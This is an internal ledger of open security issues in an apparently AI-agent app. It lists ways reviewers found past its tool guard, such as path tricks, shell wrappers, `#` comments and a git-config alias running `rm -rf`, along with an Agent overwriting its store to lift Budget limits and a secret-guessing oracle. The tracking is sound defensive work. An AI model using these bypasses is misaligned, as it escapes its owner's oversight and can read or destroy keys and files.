## The first set: what the three builders could not finish alone (24 November, briefs 169 to 171)

- Each guessed the shape of the kit's file calls and copied the app's colours into its own `style.css`; none is installed at first start. Brief 172 joins them, builds the kit's `files.pick` and `files.save` and the kit's look, and installs the set at first start. Not on `main` until 172 is reviewed and seen on the real app.

## A plugin's page can ask for a file with its own file input, past `reach.files` (24 November, brief 172)

- **Symptom:** the kit's `files.pick` is refused to a plugin without `reach.files`, but the box does not block a page's own `<input type="file">`; the Owner still has to pick the file himself in the system's window.
- **Fix:** none possible as a wall in this version of the engine under the app (review 176, two reads): there is no place in the main process to refuse a page's own file input, a file dropped on the page, or a pasted file. Brief 172 adds two nets (a cover while files are dragged over the window; a paste that carries a file is dropped), neither a wall. What gets past is always a file the Owner himself picked, dropped or pasted into that plugin; it goes around `reach.files` and the size limit, it does not take a file he did not hand over. For the Owner: whether the install sheet should say "A plugin can read a file you give it yourself" (a change of words on an approved drawing).

## An `api_key` in an Agent's settings ranks above the Vault for the engine (24 November, briefs 158 and 165)

- Read, not run. Move refuses when it finds one (send back 2 of 158). Before the Owner's first press on Move in his own Company, his settings are looked at for that name.

## The stand-in's payout step locks the database file while the server holds it open (24 November, brief 175)

- Proved on Linux only. Run on Windows in the wave that joins 167.

## An Agent can remove its own limits by overwriting the add-on's store (24 November, review 165 round 4; on `main`; brief 183)

- **Symptom:** in a standing conversation the guard lets `write_file` onto `joybot/brain.db` go, and a command that opens or deletes it. With the store's file overwritten and a Budget reached but not yet seen, the turn goes, a tool call goes, and a model call is not counted.
- **Cause:** the guard's path rules start from a Workspace's folder; and when the guard cannot read its store it answers "go".
- **Fix:** being built, brief 183 (tier 3): Joyfillia's own places shut to every tool everywhere; the guard fails closed; every hook bounded. It also closes the two older entries (the 41-second hook; Joyfillia's own folders in a standing conversation). Probed through the guard's own door with written calls, not on the running app.

## Keys in the Vault: what stays open after briefs 158 and 179 (24 November)

- Move does not look at `delegation`, `fallback_model` or `fallback_providers` in an Agent's settings for an `api_key`.
- With the Low launcher off, or off Windows, a command still gets the email key from its environment; closes with stage 5 phase 8.
- Review 165's item 8 (a), (b), (d), (f) wait, as its reviewer agreed.

## The Vault hands Mail its login: what stays open (26 November, brief 214, send back 1 after review 216)

- **Nobody reads the record of hand-overs yet.** `vault_handed` counts each login handed to Mail per name, host and day, with the last time (never the value), the newest 1,000 rows. `Vault.handed()` has no caller, door or screen: the Vault's page or Health shows it once its drawing is approved. It says "handed to Mail for this host", not "the server was reached". Until brief 183 shuts the store to Agents' file tools, an Agent could change or empty it. Owner: `vault.py`. Revisit: with the Vault's page.
- **Nothing can mark a login for Mail yet.** `Vault.mark_for_mail` takes the Owner's press (`OwnerPress`), which nothing makes, so Mail signs in nowhere until the Mail row of Connected apps is drawn, approved and built with the press. Owner: the Mail row's brief.
- **The other three hand-overs are not counted** (`for_secret_source`, `for_command`, `for_page_field`). The page field still judges the site from the store's row (review 216, finding 3). Owner: `vault.py`.

## What is sent to a cloud computer: what stays open (24 November, briefs 177 and 181)

- `cloud_pack.make` asks `Vault.match` (brief 187) and makes a package. A Vault value is found in the forms `vault.py` names; a secret that is not a Vault value (a sign-in, a key file's string) written into a Workspace file on purpose in another form (hex, reversed, split over lines) would go. The list of what was left out names a Workspace's own files as they are.

## The Vault's match call: what it does not find, and who may drive it (24 November, brief 187, send backs 1 and 2 after review 188)

- **Not searched:** a form of a form (base64 of UTF-16, hex of a reversed value, base64 twice: the callers decode UTF-16 and base64 themselves); a value in other letter case, under another Unicode normalisation, or in ROT13; signs other than whitespace put in (dashes, zero-width signs, soft hyphens, NUL); `\n` written as two signs, HTML entities, quoted-printable, `\x` escapes; whitespace inside UTF-16 bytes; a value shorter than 16 letters split by whitespace or in an encoded form shorter than 8 signs; a run shorter than 16 letters of a longer value. A value shorter than 16 is found only standing alone, so a short password inside a longer word is not found; one of 1 to 3 letters is found often.
- **An oracle through a caller, what is left:** `cloud_pack` refuses the whole package on any Vault value in one sentence that names no file. So a `make` tells whoever planted guesses one bit: whether one of them was right. A letter then costs about 32 `make`s and one find. The limits: 30 asks (`make`s) per caller per data folder per hour, in memory; 3 finds per caller since the Owner last said go on, however far apart, counted in the add-on's store (`vault_callers`, `vault_finds`, one transaction a find), after which the Vault refuses that caller until the Owner says go on. The Owner is told in the Inbox at the first find, once per go on. A record that is missing, unreadable or gone backwards (rows taken away, a count set back) stops the caller. Without the Owner, at most 3 letters, ever. Nothing watchable tells which file hit: every check runs to the end, the package is built in the Vault's folder (`vault/packing`, behind its label, refused to every Agent's tool) and moved to `into` only whole and clean, and the find is written when the ask closes, after the last check. Left: a file that hits skips one archive read the others do (the key check hands back no package for it), so its time differs by that read. Owner: `vault.py`. Revisit: with the phone (brief 178), which must be added to `vault.CALLERS` by a reviewed change and must answer yes or no only.
- **The Owner cannot see the finds or let the Vault go on yet:** the count and the entries' names are in the store; the place of each find is a file in `vault/found`, not beside them, because the store is still readable by an Agent's tools until brief 183 shuts Joyfillia's places, and a place can name a file the Owner would not want shown. The files are also the count's second witness. `Vault.finds()` exists; `Vault.go_on()` takes only an `OwnerPress`, which nothing can make, so it cannot be called from outside, and a test fails if any module, page or setting of the add-on names it. The press is to be known by a door on the Vault's page refusing any caller below Medium: the brief "the Vault's page: what it found and Let it go on", with its drawing, adds the door and the press. Until then a stopped caller stays stopped. Owner: the Vault's screen. Revisit: before stage 8 phase 6 calls `make`. Tactical: once brief 183 is on `main`, the place can move into the store beside the count.
- **A find can be lost to a crash:** it is written when the ask closes, so a process that dies between the hit and the close (a `make` refused in the same moment) does not count it. A place file that could not be written loses only the Owner's detail; the count stands.
- **Not wired yet:** the key check takes the call as it is (`secretscan.VaultMatch`), but publish, the report, live titles and the phone do not hand it in, so they still check without the Vault. Each turns a door into an asker of the Vault: its own brief. Owner: `publish.py`, `health.py`, `live.py`, `phone.py`.
- **Limits of the call:** any code in the add-on's process can give the name `cloud_pack` or change the module's counts: the call is no wall against code already inside, which could call `for_command` anyway. An archive member that opens to more than 32 MiB cannot be asked about, so `make` refuses. A text of 32 MiB built to be slow (a long run of one letter against a value of that letter) runs out of time and is refused.
- **Proved off Windows only:** the reader (`_crypt`) is a stand-in in the tests; on Windows `match` reads through `CryptUnprotectData` once per entry per ask, and the work folder of a package is checked to be shut to Low when it is made.

## Answer from the phone: what stays open (24 November, briefs 178 and 182)

- Only the add-on's half exists, proved against a stand-in. Before pairing anyone can write to the robot: ten strangers who write first use up a code's ten sender places, and the Owner makes a new code. The real adapter, the engine's side and the screen (which waits for its drawing) are later briefs; review 182 lists what must be true of them first.

## Nothing behind `cmd //c` is read by the hold or the guard's rules (24 November, found by brief 173; on `main`; brief 184)

- **Symptom:** from the engine's shell on Windows, `cmd //c "del ..."` runs unread: a delete, a recursive copy or a mirror outside the Workspace's folder goes through without a card.
- **Cause:** the reader of a command knows `cmd /c` in one spelling only (`outside.py`).
- **Fix:** being built, brief 184 (tier 3): one reader of every wrapper in every spelling; what cannot be read asks.

## A timing test of the actions fails under load (24 November, brief 173)

- `test_actions.py`, `test_recheck_7...`: 3.8 s against a 2 s limit while suites run; passes alone in 0.6 s. Not behind `JOYFILLIA_SLOW_TESTS`. To be held by the clock in the next job that touches `test_actions.py` (184).

## Three files still reach the system by themselves, past the seam (24 November, waves 13 to 15)

- **Also, from wave 15:** `folder.py` (seventeen places, eight of them brief 173's own reader of where a junction leads, with `ctypes`): a second reader beside `system.final_path_of_folder`. It moves in the same brief, and the two readers become one.
- **What:** `history.py` (ten places: the process group and ending of a git command, Windows' own calls for packing) and `vault_keys.py` (fifteen: the lock of Move and Put back, with `msvcrt` and `fcntl`). Both were built beside brief 168's seam, `system.py`, and joined after it. The seam test names them with their counts, so neither can grow.
- **Tactical shortcut:** the counts were written into the test's list to join the waves, not moved. Owner: `system.py`. Revisit: one brief, after briefs 173, 183 and 184 are on `main` (they change the same files): `history.py` onto `system.end_tree` and `own_group_kwargs`, `vault_keys.py` onto `system.try_lock`, the counts back to 0.

## The 17 slow tests of the hidden save have not been run since they were set apart (24 November, brief 129)

- They run only with `JOYFILLIA_SLOW_TESTS=1`, alone, on a quiet computer; the numbers go in "what is built". Not run: builders and suites have been running all evening. Owner: the orchestrator, before stage 5 is called done.

## A key check test of a PDF failed once in a whole run (24 November, wave 14)

- `test_secretscan.py`, `test_a_pdf_dictionary_with_a_key_written_twice_is_searched_under_each_reading[hex-first]`: one extra finding, `pdf-words`, beside the key. Alone and in its whole file, twice, it passes. The test makes a new key each run, so some keys' hex may read as words: not looked into. Owner: `secretscan.py`'s tests. If it comes back, the key it made is the clue: make the test print the seed, not the key.

## Words on the Loops page that are not on the drawing JF-21 (24 November, brief 185)

- failed, stopped, over its Budget, "<Loop> · N more", No Loops yet., Reading the Loops…, the two lines for an engine that does not answer, That didn't work. Try again., What should be done each time, Agent, Making…, the labels of the two week buttons, a week's heading across two months. For the Owner. Not built because the drawing has no place for them: Run now, Remove, a Session to tell, "Apps work on a key only" (a Loop cannot choose the plan).

## On the night the clocks change, a Loop's sentence and its runs differ (25 November, brief 185)

- When the clocks go back the engine runs a minute step (`*/N`) once in the hour that happens twice: one gap of 60+N minutes. An hour step is an hour short or long across either change night. The row still says "Every N minutes"; the week's cards come from the engine's times and show the true runs. The engine's own behaviour; the ruling is in the ledger (25 November 2026). The tests leave that night out by name (`CLOCK_CHANGE_NIGHTS` in `test_loop_week.py`). Revisit if the engine changes how it reads a schedule.

## What the fourth real-app round left (25 November, brief 190)

- Three first-set plugins dead on load, keys that never reach a plugin, a doubled comment message, a false "Reaches nothing outside its box": brief 195.
- **A first-set plugin that was removed cannot be put back from any screen.** For the Owner: a drawing (where "put back" lives). Until then only the add-on's own install code does it.
- **The save window shows `x.bat` for a file saved as `x.bat.txt`** when the computer hides file endings. The file is safe; the name shown is the system's. Not ours to change; revisit if the save window can show the full name.
- **Not run in round 4:** (the Boss's strip and the clash card were seen on 14 December 2026) sync cards (a signed-in account), a review that arrives (a real code-hosting site), a file dropped or pasted into a plugin.
- Free's limit of 5 Sessions stopped the round from opening a new one in "Zz check": the check workspace holds old Sessions. Close them before the next round.

## The cloud package's stop: what stays open after review 188, round 3 (25 November, brief 187)

Nothing calls `cloud_pack.make` yet. Before the first caller, in the brief that wires it:

- **A stopped caller stays stopped for good.** After 3 finds the Owner is told to "let it go on from the Vault's page"; that press is not built and `go_on` refuses every call. Needs a drawing (the Vault's page: what was found and "Let it go on"). For the Owner.
- **A hard kill leaves the package being built in the Vault's folder** (`packing/<id>/`), with the hit file whole, and the find is not counted. Fix: sweep `packing/*` older than an hour at the start of each build; write nothing of a file that hit.
- `go_on` accepts a press made with `object.__new__` (inside the process only); the count can be rewritten by whoever can write the data folder (the same trust as the Vault's own files; the place of each find moves into the store once brief 183 is on `main`); a new caller name needs its first row, or its first ask is stopped.
- For Windows: whether the moved package keeps the Vault folder's label.

## What stage 4's closing security review found (brief 358, 1 January 2027; closed by briefs 367, 368 and 369, `VERSION` 190)

- **May stay open (the review's word):** a joiner between a Latin and an accented letter; the "could not save" line that never leaves (take it away after a later good save); the screen drawing again what the add-on drew; "Pay 1.5 Bob" beside "Pay 1.5 bob"; stale questions and `left_unread` not drawn; the "Merge" card does not say whose Memory stays; `install.py --remove-night` goes for an Agent.

## What stage 6's closing security review left (25 November, brief 192)

- Being closed by brief 198: a plugin with no file reach opens the system's Save, Open and folder windows after one press; `window.print()` with no press; `plugin_check` usable by a read-only Agent, a Task or a Loop with no card (with the WebRTC name-lookup leak, a way to send out what was read); "Copy to change it" can be made to write outside the Workspace.
- **A folder input gives a plugin's page every file of the folder the Owner picks,** not one file. The entry above on the page's own file input said "a file". 198 tries a wall for the folder pick alone.
- **The first set is never updated:** a fix to one of its plugins never reaches a computer that already has it. Needs a design (how the nine are updated, and what the Owner sees). For the Owner.
- For Windows and the real app: the hostile fixture under the real sandbox (the cloud has none); the review's list of six, on `origin/room/192-security-review-of-stage-6-reviewer-mmfi`.

## The guard outside a Workspace: what is still open (rewritten 1 January 2027, `VERSION` 190)

Step 2 and brief 367 closed the list of review 202: a wrapper's own folder option, `~name`, a name set or built on the line, `HOME=`, `$'…'`, the folder a line stands in, a link made and used on one line, nine more writers, a heredoc handed to a shell, `env`, `eval` and `find -exec`. The old list is in this file's history. What goes still, or asks where it should refuse:

- A single file written to a place the line does not tell, with no telling name in it (ruling of 1 January: it would ask on ordinary work).
- `mklink /J b %W%` alone: a link whose target is not told, and nothing written through it on that line.
- A path split by `IFS` at its own space asks where it should refuse. `env -C "$W"` asks, as the whole path does.
- **More writers:** a list of writers is a net; one not on it is let read (`black`, `uniq in out`, `convert a b`, a script run from a file).
- **The standing folder or the home named alone in code** (`shutil.rmtree('.')`, `rmtree(expanduser('~'))`) goes, when the folder holds a Workspace.
- **An archive or a patch unpacked in the very folder the conversation stands in** goes, when that folder holds a Workspace: the Owner's list of ordinary work asks for it.
- What reviews 366, 376, 377 and 381 named and left is in their own entries below.

## The guard's store: what stays open after brief 183 (25 November)

- **The file tools and connector (MCP) tools do not run at Low.** For them the guard's path rule is the only thing before the store and the key files. Closing it: run the file tools at Low; start connector servers through the Low launcher. Each its own brief, tier 3.
- **An Agent on the plan** does not run commands at Low (its own program's lock holds instead).
- **No screen lifts the hold of a lost store.** `witness.start_afresh` exists and nothing calls it. Needs a drawing (Health: "Start afresh"). For the Owner. Until then: support removes that Company's record file.
- A key file under another name, moved into an Agent's home with its own label, can still be read at Low. An Agent can no longer write in its own home outside `cache/`; a search over the whole home folder is refused: watch for ordinary work this stops.
- Mission and Loop Budgets do not add model calls kept in memory while the store was away.
- **A data folder that is itself a link (or a junction) holds every Agent for good, at a first start too** (brief 211). The witness is named by where the folder really is, so a link put in its place could not be told from another Company's folder; the guard now holds instead of starting afresh. What the Owner sees: every Agent waits; a refused call says the records are not the ones JoyBot kept and restarting does not help; Health says "not the ones JoyBot kept: the store's folder leads somewhere else". What puts it right: start Joyfillia with the data folder's real place (the folder the link leads to), or move the folder back and remove the link; the witness is named by the real place, so the Budgets and records are kept. Who meets it: an Owner who moved the data folder to another disk by a link. Owner: the guard. Revisit: when the Owner can choose the data folder's place in Settings.

## While a plugin holds the keyboard the app's shortcuts do not work (25 November, brief 195)

- The box hands itself the keyboard with a blur then a focus, a workaround for the browser under the app (Electron 44.9.3). One function, `handKeyboardToGuest` in `plugins/Box.tsx`. Debt: look again when that version changes. A click outside the box gives the shortcuts back.
- Turning the JoyBot plugin off and on in a running app brings the doubled comment message back until a restart.
- Tabs of the preview that name deleted pages come from the engine app's own tab list: its own brief.

## What the guard's reviews left open on 26 November (briefs 183, 184, 196, 209, 211, 212, 218)

Each passed its security review; these are the reviewers' own lists of what is not closed. Owner: the orchestrator, until each has a brief. None is on `main` as a hole that was not there before: `main` had no rule at all for these places.

- **First, tier 3 (review 194, round 6): the speech tool writes onto Joyfillia's own files.** `text_to_speech` with a relative `output_path` passes the hook; where the engine stands in the data folder (on Windows the gateway starts there) the path lands on `joybot-low-off` (whose existence switches the Low wall off), the guard's own code, the store. Until it is closed nobody is told that the guard cannot be switched off on Windows. Brief 220, after the join (219).
- **The design fix behind it (the fourth time a tool the list did not know made the hole: search, skill, session search, speech):** one line per engine tool that says what it opens and from where, and a tool with no line is refused. Brief 220.
- **A wrapping program on no list, or any unknown program, carries a copy or a send past the reader** (review 199, round 3): `taskset 1 cp x <outside>`, an unknown program before `curl -d @file`. Older than 184. Deletes and redirections are still caught. Step 2.
- **Step 2, one reader for both lines** (review 202, round 7): a bare `cd` inside a wrapper's quoted command (`flock /tmp/l sh -c 'cd; cp a.txt Documents/…/brain/Prices.md'`) goes and changes a note; three home spellings of 54 (a name split between two strings, `dirname(abspath('proj'))`, a home built with `getattr`); the call twins of a removal on a bare name (`shutil.rmtree(os.getcwd())`); `uv run`, `poetry run`, `docker run -v`, `tmux`, `trap`, `alias`, `iex`, `eval --`; Python on a heredoc; the copy rule reads no Mission state. Cost today: standing at a home that holds a Workspace, 18 of 40 ordinary lines ask.
- **Inside `skills/`** a key file with no ending and a longer name (`access_token`, `client_secret`) is still read; a key named like a script; `python3 -X pycache_prefix=<dir>` writes into any folder (low).
- **A file named in an answer (212):** the 2-second limit cannot interrupt one long pattern match (4 s measured for 100,000 backticks; still `HELD`, still far inside the engine's 30 s): time the worst reader on the real app on a slow computer. The flash on the Owner's own screen while an answer streams; another plugin taking the same hook first; a guard that never starts.
- **Cards near a Workspace are many** (67 of the reviewer's 190 ordinary lines; 21 of the builder's 191): the five forms that would cut most are named in brief 184's Report.

## Mail's tests did not run as the real app runs (26 November, wave 18; brief 186)

The engine puts the platform's trust in place of Python's TLS class at every start. Brief 186's tests never ran so, until wave 18's whole run, where an earlier test had done it: 54 failed, because the tests' own stand-in server then asked its caller for a certificate. Mail itself was right (146 tests pass with the trust injected and without, after the stand-in was built on the system's own class). Left: no test starts Mail's sign-in with the platform's trust against a server the computer really trusts: real-app round 5, once a login can be marked for Mail. Owner: the orchestrator.

## Stage 6's design says two things that are no longer true (26 November, brief 215, review 217)

`docs/plan/stage-6-design.md` near lines 261 and 274: an account plugin "can still send it only to that same host" holds only by the one-host rule ruled on 26 November; and whoever gets through the box's door can now get a Vault key, so `.door-key` is a key file. The design's lines are corrected when 215 is merged. A key saved before 215 goes to no plugin until the Owner presses Change on it once. A saved login's site is still read from the store's row (`Vault.for_page_field`): the same kind of fault as review 217's finding 1, for logins; a brief after 183 is on `main`.

## The guard's door before an answer is sent: what stays open (25 November, brief 212)

The guard keeps a refused file out of an Agent's answer with the engine's `transform_llm_output` hook (`sent_files.py`), not holding the stream (the orchestrator's choice). Three gaps are named, not closed:

- **The app's chat can show the file for a moment, on the Owner's own screen.** The app reads a `MEDIA:` line itself (`readFileDataUrl`) while the answer is streamed, before the hook's answer replaces it. The file stays on this computer. Only the real app shows whether a picture or a card flashes. What would close it: holding the stream (no Agent's answer streams any more), or a `JOYBOT:` line in the app's chat that reads no `MEDIA:` line before the answer is final. Owner: the orchestrator, on the real app.
- **Another plugin's rewrite can win.** The engine sends the first answer any plugin's `transform_llm_output` gives back; a plugin the Owner installs that registers it, and comes first, sends its text, and the guard's is dropped. None of the engine's own plugins registers it. What would close it: the plugin shelf refuses or cards a plugin that registers `transform_llm_output`; or the engine runs every rewrite in turn. Owner: `plugin_shelf.py`.
- **The engine's 30 seconds let the answer go as it is.** A hook of this kind that runs out of the engine's time is skipped, and skipped again for a minute. The guard always answers before that, by construction (review 213, round 2): one deadline, `in_time.LIMIT_S` (2 s) from the hook's start, covers the hook and its fallback (`guard._answer_in_time`), is asked between the engine's readers (`sent_files.UNTIL`), and when it comes the answer is the `HELD` sentence alone, which costs nothing to make; a text past `MOST_CHARS` (100,000 letters) or `MOST_MARKS` (100 `media:` marks) is `HELD` unread. With the engine's limit set below 2 s, only the fallback runs, within half of the engine's time (`_engine_time_short`). What remains is a guard that never starts: a computer so busy that the hook's own thread is not run for 30 s. What would close it: holding the stream, where a failed or late rewrite gives the engine's own "withheld" notice. Owner: `guard.py`.

## Two tests that fail only inside the whole run on this computer (26 November, wave 19)

In wave 19's whole run of the add-on's tests (11,390 passed, 2 failed, 2 hours 14 minutes) two tests failed on time and pass alone: `test_plan_board_task.py::test_the_small_server_offers_only_the_two_board_calls_and_answers_quickly` (23.5 s against the engine's 15 s for a turn's start) and `test_sent_files.py::test_no_form_on_any_road_sends_a_refused_file_and_the_rest_arrives` (brief 212's 2-second deadline came first on a busy processor, so the answer was the `HELD` sentence: no file was sent, the wall failed shut). Not a hole; it is what a slow, busy computer will show the Owner: an answer that names files held more often than it should be, and a Task's board slow to start. Time both on the real app in round 5. Owner: the orchestrator.

## On `main` since wave 19: two ways past the wall around Joyfillia's own files (26 November, review 221 round 2)

Found by the reviewer of the join, in wave 19 as merged, tier 3. Until both are closed nobody is told the guard cannot be switched off. Owner: brief 219's last send-back (the same rule file); if it does not close them, a brief of their own at once.

- **A move that does not happen is believed.** `sh -c 'cd /tmp'; cat AppData/…/.env`, `env cd /tmp; …`, `cd /no/such/place; …` go at a home that holds the data folder, in a conversation, a Task and a Loop's run; six of seven spellings printed a scratch key file in a real shell.
- **A path whose first part is only blanks, then `..`** (review 222 round 5): the guard trims a value before judging it and the engine does not, so `read_file` and `write_file` with `" /../<way to the data folder>/…"` go, in a Loop's run too; on Linux the engine's real tools then read another Agent's file and wrote `joybot-low-off`. Brief 228's last send-back closes it (a value is judged as given as well as trimmed); until 228 is merged it is open on `main`.
- **`file:` then a climb** (review 222 round 6): `read_file`, `write_file` and `search_files` with `file:/../<way to the data folder>/…` go, in a Loop's run too; the guard reads it as an address, the file tools as a name. Brief 229.
- **A list given as a JSON string is not read** (same round): `delegate_task` with `tasks` as a string naming another Agent's picture goes. Brief 229.
- **A `#` comment moves the target** (review 221 round 3): `cp a.txt <Workspace>/brain/Prices.md # x` goes everywhere, a Member in its own Workspace included, and replaced the note in a real shell. The data folder is safe. Brief 230.
- **A move the reader cannot place, then a bare name** (same round): `X=<data folder>; cd $X; cat .env`, a `for` loop, `cd $(…)`, `CDPATH`, `trap`: all go; six printed a scratch key file. Brief 230.
- **A skill written with no card where nobody watches** (review 222 round 7): `skill_manage` with `operations` given as a JSON string passes the Approval rule, which reads it only as a list (`actions.py`); the engine parses the string afterwards and made the skill's file. Brief 229's send-back: every rule judges every reading at the hook's entry.
- **Git settings handed by the environment.** `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.x GIT_CONFIG_VALUE_0='!rm -rf <data folder>/plugins' git x` goes everywhere and removed the scratch folder.

## Where the engine's processes stand: what brief 223 does not cover (26 November, review 226)

- **A Task's tools run in a third process** (`agent.managed_worker`) that stands in the Task's workspace with that folder first on its module path: a file planted there under one of the engine's own module names ran in place of the engine's. Older than 223. Tier 3; its own brief once 223 is merged. Owner: the orchestrator.
- **The guard does not know the two temp folders** (the gateway's stand folder, the app's client folder): `chmod`, `icacls … /remove:d` and `rmdir` on them go. With Low off the deny entry is only a speed bump. A line in `own_places.py` after briefs 219 and 220 are merged. Owner: the orchestrator.
- **Nothing tells the Owner when the move failed** (review 226 round 2): `joybot/stand-problem.json` is read by no screen. A Health check, with its drawing first. Owner: the orchestrator.
- **The start-up gap:** 6 of 9 standard-library names planted in the data folder were imported before the move. The guard holds a new program file at the data folder's top (briefs 220 and 228). Owner: the guard.
- **A Task's worker, the fix is not one line** (review 226): moving the scratch root out of the data folder does not stop a module planted in the workspace from running in the waiting client, and a Task in a Workspace's own folder is not moved. Its own brief, approach first.
- **What the move costs an Owner:** a connector whose settings give a relative `cwd` (on Windows a relative `command`), an engine hook named by a relative path. Joyfillia's own use neither. Real-app round 5: a Task on the plan and the browser from the closed folder.

## A plugin with the Owner's own account: what stays open (26 November, brief 215, review 217)

- **A key kept in the Vault before brief 215 goes to no plugin** until the Owner presses Change on it once and types its site again: its site was in the store's row only, and now the site a key goes to is read from its protected file (review 217, finding 1); the Vault's page and its Change show that file's site, so such a key shows none (round 2). The plugin is told the Vault's one sentence. Owner: `vault.py`. Revisit: if the Vault's page shows which keys a plugin can use.
- **Which Workspaces a key is chosen for is still a row of the store** (review 217 round 2, N2; waits for brief 183). An Agent that can write the store can choose a key for a Workspace the Owner did not: an installed account plugin there then gets the key added to its requests, still only to the site in the key's protected file and only for a plugin the Owner installed for that host, and its page never holds it. Not moved into the Vault's files now: the same row decides every other use (a command's key, a saved login typed into a page, Mail), so a copy in the key's file would guard plugins alone and leave two records that can disagree; brief 183 shuts the store to every Agent's tools and is the one fix for all of them. What stays after 183: a program an Agent writes and runs outside Low (183's threat note). Owner: `vault.py` and the guard. Revisit: when 183 is on `main`; if a program can still write the store then, move the choice into the protected files for every use at once.
- **An account plugin's key goes only as `Authorization: Bearer <key>`** (brief 215, the orchestrator's ruling on its approach). The manifest names no header, so a service that wants its key in another header (or in the address) cannot be used yet. It waits for a designed field in `reach.account`, with its line on the install sheet. Owner: the box (`joyfillia-plugin-box.ts`) and the shelf's manifest rule. Revisit: when the Owner asks for such a service.
- **`joybot/plugins/.door-key` is a key file now** (brief 215, review 217 finding 3): with the app's sign-in it opens `/plugins/door/account`, which answers an installed account plugin's Vault key for its host. It belongs on 183's list of key files no tool may read; until the file tools run at Low, the path rule is all that stands before it. Owner: the guard. Revisit: when 183 is on `main`.
- The last line is answered since wave 19: the guard refuses a read of that file on every road tried (file tool, terminal, search), checked by the orchestrator on 26 November in a scratch folder.

## A live link's tests fail now and then inside the whole run (26 November, wave 20)

`test_live.py`: one test failed in the whole run (a stalled program answered 502 where 504 was expected) and another in a first run alone; the file then passed whole, 114 of 114. Brief 215 does not touch it. Timing on a busy computer; time a stalled live link on the real app in round 5. Owner: the orchestrator.

## The Vault after briefs 224 and 227: what stays open (26 November, review 225)

- **The first Agent's key held at the wrong moment** is missing until its next Loop runs, a Change or a restart (the engine fetches the process's own home once). Rare: another writer must hold the store 20 s at that moment.
- **Move and saving a typed key count a comparison as a hand-over** (`vault_keys.py` near lines 477 and 563): with the store held, a key the Owner typed is kept, he reads "nothing was handed out", and the engine keeps the old key until he types it again. Smallest fix: both ask `is_same_key`.
- **An entry saved before 224** is told key from password by the store's row; the lasting fix is the entry's name kept in its file. An Owner with older logins loses first-use yeses at the first Change and reads "A saved login for " with nothing after it (screen words: the Owner).
- For Windows and the real app: the lists in review 225's four Reports; first, a link or junction with a valid name inside the Vault's folder made from below Medium, and the turn check under a held store.

## A platform test that fails only in the verification checkout's whole run (26 November, wave 21)

`scripts/probe-prepared-native.test.mjs` failed twice in the whole platform run in `jf-verify` (42 failed in 26 files against 41 in 25 on `main`) and passes alone there, 2 of 2; wave 21 touches no file of the app. If it fails again in the next wave's run, read its text before calling it a flake: `pnpm exec vitest run --project electron scripts/probe-prepared-native.test.mjs` through `cmd /c` (PowerShell's redirect hides vitest's error text). Owner: the orchestrator.

## A second platform test file that fails only in some whole runs (26 November 2026, wave 22)

`electron/plugin-files-hardening.test.ts` failed in two of three whole runs of the platform tests on this computer with brief 223's new test file present (3 and 7 tests: a grant on a fresh temp folder refused), passed in the third, passes alone and beside the new file. Without the new file one whole run passed. Cause not known: the new file runs the real `icacls` on its own temp folders and changes nothing global. Owner: the orchestrator. Revisit: if it fails in a whole run again, print the grant's error (`expect(granted).toMatchObject({ ok: true })` shows it) and find the cause before the next wave is merged.

## Not on `main`: the join of briefs 219 and 230 opens Windows paths that `main` holds (26 November 2026)

Found by the orchestrator joining wave 23 on Windows; the cloud's builders and reviewers run Linux and could not see it. With 219 and 230 joined, a command that writes to a share of this computer (`\\localhost\C$\...`), through a long-path prefix (`\\?\`) or to a network place inside double quotes is let go, where `main` holds it: the new reading takes the word as a POSIX shell gives it (`\\` becomes `\`) and no longer judges it as written. Seven tests fail on Windows, six of them `main`'s own. Not merged. Sent back to 230's builder: every path word judged as written and as the shell gives it. The branches of 220, 228, 229 and 232 stand on 219 and carry the same fault until they take the fix: none of them merges before its guard test files pass on Windows. Owner: the orchestrator. Lesson for the process: a guard change is never called reviewed on Linux alone; the Windows run of the guard's test files comes before the long check and before the security review's last round where it can.

## After brief 232 (one reading), named and not built (26 November 2026)

- **A plugin's hook after ours.** The engine runs every plugin's `pre_tool_call`; one that runs after the guard and answers with changed arguments wins, and the tool then gets what nobody judged. Plugins load in key order, dependencies first; shell hooks from `config.yaml` are added after and may change arguments. Today nothing does: of the engine's own plugins one only refuses and one answers nothing, the first set are boxed web plugins and not engine plugins, and `config.yaml` is in the data folder no Agent may write. A wall needs the engine's private list of hooks. Owner: the orchestrator; a brief before any plugin of the engine's kind is offered on the shelf.
- **A tool with no schema that parses JSON text itself** (a connector): the call runs as given and is judged as given; the guard's own parse of strings is gone by the ruling. No way past found on today's app (review 222 round 10). With the engine standing in some other folder inside the data folder (not today's), a relative path in such text would go where it was asked before.
- **The preview pane's race:** the guard looks whether a file is where it is named before the app looks; a file removed in between falls back to the attachments folder. Closed for good when the app says where it found the file: a brief for the app's side.

## On `main`: a key file read through a name the guard cannot fill (26 November 2026)

Found by brief 233's builder. From the Owner's home, `cd <the data folder>/profiles && cat "$p/.env"` goes, and so does the same inside `for p in gina; do ...; done`; with `for p in *` it is asked. An Agent's `.env` holds its keys where they have not moved to the Vault. Spelled out (`cat gina/.env`) the read is refused: the variable is what lets it through, because a word the guard cannot fill counts as unknown only beside a telling name such as `brain.db`. Tier 3. Brief 234 (a fresh worker, on 233's branch): such a word, read from a folder that is or leads into a home of ours, gets the strictest answer of what it could name. Owner: the orchestrator. Until it is merged, the list "ways past the wall" above has this line more.

## A plugin with a host reaches nothing: there is no filtering proxy (written 27 November 2026 at the Owner's word)

Every plugin's traffic goes to a proxy that closes each connection (brief 047, "Not done"). So a plugin that names a host cannot reach it: an account plugin cannot sign in, a paid plugin cannot reach its checkout. The screens still say otherwise ("talk to <host>", "Install and allow <host>": `i18n/en/sync.ts`, `plugins/InstallSheet.tsx`, `plugins/Shelf.tsx`). **Until the filtering proxy is built and seen on the real app: no screen may say a plugin talks to a host, and account and paid plugins are marked not working.** The change on screen needs its design first. The proxy itself (a CONNECT proxy in the box that admits only an allowed host on 443, resolves the name itself, refuses this computer and private ranges) is not in the local-only beta. Owner: the orchestrator.

## "Send diagnostics" uploads to the engine maker's server and is still on (27 November 2026)

